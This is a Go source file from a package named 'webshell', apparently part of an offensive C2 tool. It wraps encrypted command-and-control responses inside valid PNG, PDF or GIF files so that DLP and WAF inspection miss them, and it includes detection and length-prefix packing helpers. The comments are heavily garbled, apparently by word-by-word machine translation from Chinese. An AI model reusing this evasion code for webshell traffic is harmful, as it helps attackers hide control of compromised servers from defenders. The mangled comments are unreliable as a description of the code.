package webshell

// disguise.go — C2 trafficfakeinstallallowdevicechain。
//
// and encoders ofdivide工：Encoder decideset「secrettextlongwhatsample」（AES/XOR/Base64），Disguise decideset
// 「secrettext塞enterwhichtypefileoutside壳here」。enableafterresponsebodynotagainisnakedsecrettext，andisonecountstructuremergewayof
// PNG / PDF / GIF：trafficsidelooktoofisonesecondarygeneralpassofimageordocumentationdownload，DLP、WAF ofresponsebody
// 特征matchalsohitnottoencryptiontrafficthisbody。
//
// agreement：
//   - Wrap mustproduceoutputcanbystandardsolvecodedevice（browsedevice / image/png / PDF 阅readdevice）connectreceiveofallowdevice；
//   - Unwrap fornotknowofinputreturnerrorandnotis猜，callwayaccording tothisbackexittonakedsecrettextpath；
//   - allowdevicehereofsecrettextbitsetis「solvecodeafteroftaildepartment」，standardsolvecodedevicebyheaddepartment尺寸readfull像素i.e.stop，
//     multipleremainingdatabyignore，thereforeimageshowcompletefullcorrectusually。

import (
	"encoding/binary"
	"errors"
	"fmt"
	"sort"
	"strings"
)

// Disguise onetypeallowdevicefakeinstallchain。
type Disguise interface {
	// Name chainname，and webshell_targets.disguise fieldonecause：png / pdf / gif。
	Name() string
	// ContentType responsebodyshouldhaveof Content-Type。
	ContentType() string
	// Wrap tosecrettextsealinstallbecomemergewayallowdevice。
	Wrap(secret []byte) ([]byte, error)
	// Unwrap fromallowdeviceingetoutputsecrettext；inputnotisthischainallowdevicewhenreturnerror。
	Unwrap(container []byte) ([]byte, error)
}

var disguiseRegistry = map[string]Disguise{}

func registerDisguise(d Disguise) { disguiseRegistry[d.Name()] = d }

func init() {
	registerDisguise(pngDisguise{})
	registerDisguise(pdfDisguise{})
	registerDisguise(gifDisguise{})
}

// GetDisguise bynamecharactergetfakeinstallchain。emptystring / none / off return (nil, nil) tableshownotfakeinstall。
func GetDisguise(name string) (Disguise, error) {
	n := strings.ToLower(strings.TrimSpace(name))
	if n == "" || n == "none" || n == "off" {
		return nil, nil
	}
	if d, ok := disguiseRegistry[n]; ok {
		return d, nil
	}
	return nil, fmt.Errorf("unknownfakeinstallchain %q，optional: %s", name, strings.Join(DisguiseNames(), " / "))
}

// DisguiseNames alreadyregisterofchainname（arrangesequenceafter，useatboundaryfacebelowpullanderrorprompt）。
func DisguiseNames() []string {
	out := make([]string, 0, len(disguiseRegistry))
	for k := range disguiseRegistry {
		out = append(out, k)
	}
	sort.Strings(out)
	return out
}

// DetectDisguise byfilesignaturejudgmentallowdevicetype，notidentifyreturnemptystring。
// 剥壳whenusenotabove（configurationalreadypointbrightchain），useat「automaticidentify」andtestassert。
func DetectDisguise(b []byte) string {
	switch {
	case len(b) >= 8 && string(b[:8]) == string(pngSignature):
		return "png"
	case len(b) >= 5 && string(b[:5]) == "%PDF-":
		return "pdf"
	case len(b) >= 6 && (string(b[:6]) == "GIF87a" || string(b[:6]) == "GIF89a"):
		return "gif"
	}
	return ""
}

// packSecret payloadareaformat：4 bytebigendlength + secrettext。
//
// carrylengthfrontsuffixisis了should付「allowdevicetaildepartmenthavefillor脏data」of情况：GIF needneedto像素repairfull w×h，
// allowdevicealsocancanbyintimedeviceappendbyte，onlyhavelengthfrontsuffixcan精confirmbitrealboundary。
func packSecret(secret []byte) []byte {
	out := make([]byte, 4+len(secret))
	binary.BigEndian.PutUint32(out, uint32(len(secret)))
	copy(out[4:], secret)
	return out
}

// unpackSecret bylengthfrontsuffixgetoutputsecrettextandcheckboundary。
func unpackSecret(tail []byte) ([]byte, error) {
	if len(tail) < 4 {
		return nil, errors.New("payloadareapassed短，lacklengthfrontsuffix")
	}
	n := int(binary.BigEndian.Uint32(tail))
	if n <= 0 || 4+n > len(tail) {
		return nil, fmt.Errorf("payloadlengthnonway: %d（canuse %d byte）", n, len(tail)-4)
	}
	return tail[4 : 4+n], nil
}
